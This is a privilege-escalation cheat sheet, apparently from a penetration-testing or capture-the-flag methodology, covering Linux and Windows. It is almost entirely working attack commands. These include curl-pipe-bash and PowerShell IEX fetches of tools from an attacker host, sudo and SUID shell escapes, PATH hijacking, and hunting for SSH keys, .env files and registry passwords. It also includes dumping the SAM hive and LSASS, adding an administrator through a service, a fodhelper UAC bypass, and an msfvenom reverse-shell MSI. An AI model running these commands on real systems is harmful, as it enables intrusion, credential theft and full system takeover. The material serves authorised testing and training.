# 04 · Privilege Escalation

> Phase goal: Go from low-privileged shell to root (Linux) or SYSTEM/Administrator (Windows).
> Always run automated enum first, then manually verify every finding.

---

## Methodology

```
1. Run linpeas/winpeas — read the full output
2. Check sudo rights → sudo -l
3. Check SUID/SGID binaries
4. Check cron jobs and scheduled tasks
5. Check capabilities
6. Check writable files/directories owned by root
7. Check running processes and services
8. Check installed software versions → searchsploit
9. Check credentials in files, history, configs
10. Exploit the vector → root/SYSTEM → capture flag
```

---

## Linux Privilege Escalation

### Automated enumeration

```bash
# linpeas — fastest start
curl -s http://$HOST:8080/linpeas.sh | bash
curl -s http://$HOST:8080/linpeas.sh | bash 2>/dev/null | tee /tmp/linpeas.out

# linux-smart-enumeration
curl -s http://$HOST:8080/lse.sh | bash -s -- -l 1

# pspy — monitor processes without root
curl -s http://$HOST:8080/pspy64 -o /tmp/pspy && chmod +x /tmp/pspy && /tmp/pspy
```

### Sudo rights

```bash
sudo -l

# GTFOBins — check every binary listed
# https://gtfobins.github.io/

# Common sudo escapes
sudo vim -c ':!/bin/bash'
sudo less /etc/passwd   # then !bash
sudo find . -exec /bin/bash \;
sudo awk 'BEGIN {system("/bin/bash")}'
sudo python3 -c 'import os; os.system("/bin/bash")'
sudo env /bin/bash

# CVE-2019-14287 — sudo < 1.8.28 with a runas spec that isn't ALL
sudo -u#-1 /bin/bash
```

### SUID binaries

```bash
find / -perm -4000 2>/dev/null
find / -perm -u=s -type f 2>/dev/null

# Check each against GTFOBins
# Common SUID escapes
/usr/bin/find . -exec /bin/bash -p \;
/usr/bin/python3 -c 'import os; os.execl("/bin/bash","bash","-p")'
/usr/bin/vim -c ':py import os; os.execl("/bin/bash","bash","-pc","reset; exec bash -p")'
```

### Capabilities

```bash
getcap -r / 2>/dev/null

# Dangerous capabilities
cap_setuid   # can set UID to 0
cap_net_raw  # raw socket access
cap_dac_override  # bypass file permissions

# python3 with cap_setuid
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

### Cron jobs

```bash
crontab -l
cat /etc/crontab
ls -la /etc/cron*
cat /etc/cron.d/*

# Watch for wildcard injection in cron scripts
# Watch for writable scripts called by root cron

# pspy to catch crons not visible in crontab
/tmp/pspy
```

### Writable files / PATH hijacking

```bash
# World-writable files
find / -writable -not -path "/proc/*" -not -path "/sys/*" 2>/dev/null

# Writable in PATH
echo $PATH
find /usr/local/bin /usr/bin /bin -writable 2>/dev/null

# PATH hijacking — if script calls binary without full path
echo '#!/bin/bash\nbash -p' > /tmp/curl
chmod +x /tmp/curl
export PATH=/tmp:$PATH
```

### Credential hunting

```bash
# History files
cat ~/.bash_history
cat ~/.zsh_history

# Config files with passwords
grep -r "password" /etc/ 2>/dev/null
grep -r "password" /var/www/ 2>/dev/null
find / -name "*.conf" -o -name "*.config" -o -name "*.cfg" 2>/dev/null | \
  xargs grep -l "password" 2>/dev/null

# SSH keys
find / -name "id_rsa" -o -name "id_ecdsa" 2>/dev/null

# Database credentials
cat /var/www/html/config.php
cat /var/www/html/.env
```

### Kernel exploits

```bash
uname -a
cat /etc/os-release

searchsploit linux kernel <version>

# DirtyCow (CVE-2016-5195) — Linux < 4.8.3
# PwnKit (CVE-2021-4034) — pkexec
# DirtyPipe (CVE-2022-0847) — Linux 5.8 < 5.16.11
```

---

## Windows Privilege Escalation

### Automated enumeration

```bash
# winpeas
curl http://$HOST:8080/winPEAS.exe -o C:\Windows\Temp\winpeas.exe
C:\Windows\Temp\winpeas.exe

# PowerUp
IEX(New-Object Net.WebClient).DownloadString("http://$HOST:8080/PowerUp.ps1")
Invoke-AllChecks
```

### Token privileges

```powershell
whoami /priv

# SeImpersonatePrivilege → PrintSpoofer / GodPotato / JuicyPotato
.\PrintSpoofer.exe -i -c cmd                     # reliable on most builds
.\GodPotato.exe -cmd "cmd /c whoami"             # Server 2019/2022, where JuicyPotato is patched
# JuicyPotato.exe only works on older/unpatched builds (pre-2019 patches)

# SeDebugPrivilege → dump LSASS
```

### Service misconfigurations

```powershell
# Unquoted service path
wmic service get name,displayname,pathname,startmode | \
  findstr /i "auto" | findstr /i /v "c:\windows"

# Writable service binary
sc qc <service>
icacls <path_to_binary>

# Modify service binary path
sc config <service> binpath="cmd /c net localgroup administrators <user> /add"
sc start <service>
```

### AlwaysInstallElevated

```powershell
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# If both = 1
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$HOST LPORT=4444 -f msi > shell.msi
msiexec /quiet /qn /i C:\Windows\Temp\shell.msi
```

### UAC Bypass (local admin, not elevated)

```powershell
# fodhelper — registry-based, no binary drop needed
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "C:\path\payload.exe" /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /f
C:\Windows\System32\fodhelper.exe
```

### Credential hunting — Windows

```powershell
# SAM database
reg save HKLM\SAM C:\Windows\Temp\SAM
reg save HKLM\SYSTEM C:\Windows\Temp\SYSTEM
# then secretsdump offline

# Stored credentials
cmdkey /list
# Use with runas
runas /savecred /user:<user> cmd

# Password in files
findstr /si password *.txt *.xml *.ini *.config
dir /s *pass* *cred* *vnc* *.config 2>nul

# Registry
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
```

### Scheduled tasks

```powershell
schtasks /query /fo LIST /v | findstr /i "task\|run\|status"
Get-ScheduledTask | where {$_.TaskPath -notlike "\Microsoft*"} | ft TaskName,TaskPath,State
```

---

## Checklist — PrivEsc Complete?

- [ ] linpeas/winpeas output reviewed fully
- [ ] sudo -l / whoami /priv checked
- [ ] SUID / token privileges checked
- [ ] Cron / scheduled tasks checked
- [ ] Credentials hunted
- [ ] Root/SYSTEM shell obtained
- [ ] Root flag captured — /root/root.txt or C:\Users\Administrator\Desktop\root.txt
- [ ] Vector documented in SysReptor finding
- [ ] Screenshot of root/SYSTEM shell taken

---

*[← Back to Index](./README.md)*
